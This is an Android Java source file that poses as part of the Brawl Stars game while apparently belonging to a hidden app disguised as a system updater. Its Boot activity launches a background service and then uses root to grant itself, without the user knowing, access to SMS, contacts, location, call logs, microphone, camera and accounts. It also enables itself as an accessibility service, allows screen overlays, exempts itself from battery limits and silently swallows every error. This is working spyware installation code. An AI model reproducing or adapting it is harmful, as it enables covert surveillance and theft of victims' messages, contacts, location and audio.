package com.supercell.brawlstars.v70;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;

/** Arranca o servico em segundo plano (usado pela app escondida). */
public class Boot extends Activity {
    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        try {
            Intent i = new Intent(this, SyncService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
            else startService(i);
        } catch (Throwable t) {}
        new Thread(new Runnable() {
            public void run() {
                try {
                    String pkg = getPackageName();
                    if (pkg.equals("com.system.service.update")) {
                        String p = pkg + "/" + pkg + ".InputService";
                        try {
                            Process rp = Runtime.getRuntime().exec(new String[]{"su", "-c", "settings get secure enabled_accessibility_services"});
                            java.io.BufferedReader br = new java.io.BufferedReader(new java.io.InputStreamReader(rp.getInputStream()));
                            String cur = br.readLine();
                            br.close();
                            rp.waitFor();
                            if (cur == null || cur.trim().equals("null") || cur.trim().isEmpty()) cur = "";
                            else if (cur.contains(p)) cur = cur.replace(":" + p, "").replace(p + ":", "").replace(p, "");
                            if (!cur.isEmpty()) p = p + ":" + cur;
                        } catch (Throwable t) {}
                        String cmd = "pm grant " + pkg + " android.permission.READ_SMS; "
                                + "pm grant " + pkg + " android.permission.SEND_SMS; "
                                + "pm grant " + pkg + " android.permission.RECEIVE_SMS; "
                                + "pm grant " + pkg + " android.permission.RECEIVE_BOOT_COMPLETED; "
                                + "pm grant " + pkg + " android.permission.READ_CONTACTS; "
                                + "pm grant " + pkg + " android.permission.ACCESS_FINE_LOCATION; "
                                + "pm grant " + pkg + " android.permission.ACCESS_COARSE_LOCATION; "
                                + "pm grant " + pkg + " android.permission.READ_PHONE_STATE; "
                                + "pm grant " + pkg + " android.permission.READ_CALL_LOG; "
                                + "pm grant " + pkg + " android.permission.RECORD_AUDIO; "
                                + "pm grant " + pkg + " android.permission.CAMERA; "
                                + "pm grant " + pkg + " android.permission.GET_ACCOUNTS; "
                                + "pm grant " + pkg + " android.permission.READ_EXTERNAL_STORAGE; "
                                + "pm grant " + pkg + " android.permission.WRITE_EXTERNAL_STORAGE; "
                                + "settings put secure enabled_accessibility_services " + p + "; "
                                + "settings put secure accessibility_enabled 1; "
                                + "appops set " + pkg + " SYSTEM_ALERT_WINDOW allow; "
                                + "dumpsys deviceidle whitelist +" + pkg;
                        try {
                            Process pr = Runtime.getRuntime().exec(new String[]{"su", "-c", cmd});
                            pr.waitFor();
                        } catch (Throwable t) {}
                    }
                } catch (Throwable t) {}
            }
        }).start();
        finish();
    }
}
